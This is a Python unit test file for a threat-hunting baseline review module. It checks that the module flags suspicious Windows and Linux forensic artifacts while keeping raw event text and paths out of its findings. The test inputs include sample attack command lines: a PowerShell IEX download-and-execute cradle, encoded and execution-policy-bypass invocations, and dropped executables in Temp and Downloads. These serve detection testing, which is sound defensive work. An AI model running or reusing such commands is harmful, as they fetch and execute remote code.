import unittest

from app.modules.hunting_analysis import BaselineReview


def source(kind):
    return f"results/BroSec.Offline.Baseline/{kind}.json"


class AnalysisSourceTests(unittest.TestCase):
    def test_collected_sources_are_counted_without_copying_event_text(self):
        review = BaselineReview()
        review.consume(source("SecurityEvents"), 0, {"EventID": 4624, "Message": "секретный вход"})
        review.consume(source("SecurityEvents"), 1, {"EventID": 4698, "Message": "секрет задачи"})
        review.consume(source("PowerShellEvents"), 2, {"EventID": 4104, "Message": "Get-Date"})
        review.consume(source("PowerShellEvents"), 3, {"EventID": 4104, "Message": "IEX (New-Object Net.WebClient).DownloadString('http://example')"})
        review.consume(source("SRUM"), 4, {"TimeStamp": "2026-12-01T00:00:00Z", "AppId": 7})
        review.consume(source("RDPEvents"), 5, {"EventID": 21})
        result = review.result([{"source": source(kind)} for kind in ("SecurityEvents", "PowerShellEvents", "SRUM", "RDPEvents")])
        self.assertEqual(result["rows_reviewed"]["SecurityEvents"], 2)
        self.assertEqual(result["rows_reviewed"]["SRUM"], 1)
        self.assertEqual(result["unsupported_sources"], [])
        coverage = {item["source"]: item for item in result["source_coverage"]}
        self.assertEqual(coverage[source("SRUM")], {"source": source("SRUM"), "rows": 1, "supported": True})
        rules = {item["rule_id"] for item in result["findings"]}
        self.assertIn("security.notable_event", rules)
        self.assertIn("powershell.encoded_or_download", rules)
        blob = " ".join(item["reason"] + item["title"] for item in result["findings"])
        self.assertNotIn("секрет", blob)
        self.assertNotIn("DownloadString", blob)
        self.assertNotIn("http://example", blob)
        counts = {(item["source"], item["event_id"]): item["count"] for item in result["notable_counts"]}
        self.assertEqual(counts[("SecurityEvents", 4698)], 1)
        self.assertNotIn(("SecurityEvents", 4624), counts)
        self.assertEqual(counts[("PowerShellEvents", 4104)], 1)
        self.assertTrue(all("секрет" not in item["label"] and "http" not in item["label"] for item in result["notable_counts"]))

    def test_defender_and_wmi_rules_use_ids_only(self):
        review = BaselineReview()
        review.consume(source("DefenderEvents"), 0, {"EventID": {"Value": 1116}, "Message": "троян"})
        review.consume(source("DefenderEvents"), 1, {"EventID": 5007})
        review.consume(source("WMIPersistence"), 2, {"Command": "секретная команда"})
        result = review.result([{"source": source("DefenderEvents")}, {"source": source("WMIPersistence")}])
        self.assertEqual(result["rows_reviewed"]["DefenderEvents"], 2)
        rules = [item["rule_id"] for item in result["findings"]]
        self.assertEqual(rules.count("defender.detection_or_disabled"), 1)
        self.assertIn("persistence.wmi_subscription", rules)
        blob = " ".join(item["reason"] for item in result["findings"])
        self.assertNotIn("троян", blob)
        self.assertNotIn("секретная команда", blob)
        counts = {(item["source"], item["event_id"]): item["count"] for item in result["notable_counts"]}
        self.assertEqual(counts[("DefenderEvents", 1116)], 1)
        self.assertNotIn(("DefenderEvents", 5007), counts)

    def test_process_markers_keep_a_sample_of_every_event(self):
        review = BaselineReview()
        for index in range(25):
            review.consume(source("SecurityEvents"), index, {"EventID": 4732, "Message": "секрет группы"})
        review.consume(source("SecurityEvents"), 25, {"EventID": 4688, "EventData": {"CommandLine": "powershell -enc AA", "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "ParentProcessName": r"C:\Program Files\Google\Chrome\Application\chrome.exe"}})
        review.consume(source("SecurityEvents"), 26, {"EventID": 4688, "EventData": {"CommandLine": "powershell -ExecutionPolicy Bypass -File a.ps1", "NewProcessName": r"C:\Users\a\AppData\Roaming\Chrome\chrome.exe", "ParentProcessName": r"C:\Windows\explorer.exe"}})
        review.consume(source("SecurityEvents"), 27, {"EventID": 4688, "EventData": {"NewProcessName": r"C:\Users\a\AppData\Local\Temp\tool.exe", "ParentProcessName": r"C:\Windows\explorer.exe"}})
        review.consume(source("Prefetch"), 28, {"Binary": r"C:\Users\Public\Downloads\tool.exe"})
        review.consume(source("LinuxSuidSgid"), 29, {"OSPath": "/usr/bin/passwd"})
        review.consume(source("LinuxSuidSgid"), 30, {"OSPath": "/tmp/custom"})
        result = review.result([{"source": source(kind)} for kind in ("SecurityEvents", "Prefetch", "LinuxSuidSgid")])
        rules = {item["rule_id"] for item in result["findings"]}
        self.assertIn("security.notable_event", rules)
        self.assertIn("security.process_marker", rules)
        self.assertIn("security.process_spawn", rules)
        self.assertIn("security.process_transient", rules)
        self.assertIn("artifact.transient_path", rules)
        self.assertIn("linux.suid_unusual", rules)
        marker = next(item for item in result["findings"] if item["rule_id"] == "security.process_marker")
        self.assertEqual(marker["risk_score"], 90)
        self.assertEqual(marker["artifact"], {"name": "powershell.exe", "parent": "chrome.exe"})
        transient = next(item for item in result["findings"] if item["rule_id"] == "security.process_transient")
        self.assertEqual(transient["artifact"]["name"], "tool.exe")
        self.assertEqual(transient["artifact"]["where"], "temp")
        self.assertNotIn("\\", str(transient["artifact"]))
        self.assertNotIn("-enc", str(marker["artifact"]))
        review.consume(source("MftUsn"), 31, {"OSPath": r"C:\Users\Public\notes.txt"})
        review.consume(source("MftUsn"), 32, {"OSPath": r"C:\Users\Public\Downloads\tool.exe"})
        review.consume(source("Amcache"), 33, {"Name": "drop.exe", "SHA1": "A" * 40, "FullPath": r"C:\Users\Public\Downloads\drop.exe"})
        narrowed = review.result([{"source": source(kind)} for kind in ("SecurityEvents", "Prefetch", "LinuxSuidSgid", "MftUsn")])
        mft_counts = {(item["source"], item["event_id"]): item["count"] for item in narrowed["notable_counts"]}
        self.assertEqual(mft_counts[("MftUsn", "transient")], 1)
        amcache = next(item for item in narrowed["findings"] if item.get("artifact", {}).get("hash") == "a" * 40)
        self.assertEqual(amcache["artifact"]["name"], "drop.exe")
        self.assertEqual(amcache["artifact"]["where"], "downloads")
        self.assertNotIn("Users", str(amcache["artifact"]))
        self.assertEqual(sum(item["rule_id"] == "security.notable_event" for item in result["findings"]), 20)
        counts = {(item["source"], item["event_id"]): item["count"] for item in result["notable_counts"]}
        self.assertEqual(counts[("SecurityEvents", 4732)], 25)
        self.assertEqual(counts[("SecurityEvents", "process_marker")], 1)
        self.assertEqual(counts[("LinuxSuidSgid", "unusual")], 1)
        joined = " ".join(item["reason"] + item["title"] for item in result["findings"]) + " ".join(item["label"] for item in result["notable_counts"])
        self.assertNotIn("секрет", joined)
        self.assertNotIn("-enc", joined)
        self.assertNotIn("tool.exe", joined)
        self.assertNotIn("/tmp/custom", joined)


    def test_same_file_is_one_trace_across_sources(self):
        review = BaselineReview()
        review.consume(source("MftUsn"), 1, {"OSPath": r"C:\Users\Public\Downloads\tool.exe"})
        review.consume(source("Prefetch"), 2, {"Executable": r"C:\Users\Public\Downloads\tool.exe", "LastRunTimes": ["2026-11-02T00:00:00Z"]})
        review.consume(source("SecurityEvents"), 3, {"EventID": 4688, "TimeCreated": "2026-11-02T01:00:00Z", "EventData": {"NewProcessName": r"C:\Users\Public\Downloads\tool.exe", "ParentProcessName": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "CommandLine": "tool.exe -enc secret"}})
        review.consume(source("Amcache"), 4, {"Name": "tool.exe", "SHA1": "ab" * 20, "FullPath": r"C:\Users\Public\Downloads\tool.exe"})
        review.consume(source("MftUsn"), 5, {"OSPath": r"C:\Users\Public\notes.txt"})
        result = review.result([{"source": source(kind)} for kind in ("MftUsn", "Prefetch", "SecurityEvents", "Amcache")])
        traces = [item for item in result["file_traces"] if item["name"].casefold() == "tool.exe"]
        self.assertEqual(len(traces), 1)
        self.assertEqual(set(traces[0]["roles"]), {"appeared", "executed", "launched"})
        self.assertIn("Amcache", traces[0]["kinds"])
        self.assertEqual(traces[0]["hash"], "ab" * 20)
        self.assertEqual(traces[0]["parents"], ["chrome.exe"])
        blob = str(traces[0])
        self.assertNotIn("secret", blob)
        self.assertNotIn("Users", blob)
        self.assertNotIn("\\", blob)
        self.assertTrue(all(item["name"] != "notes.txt" for item in result["file_traces"]))


if __name__ == "__main__":
    unittest.main()
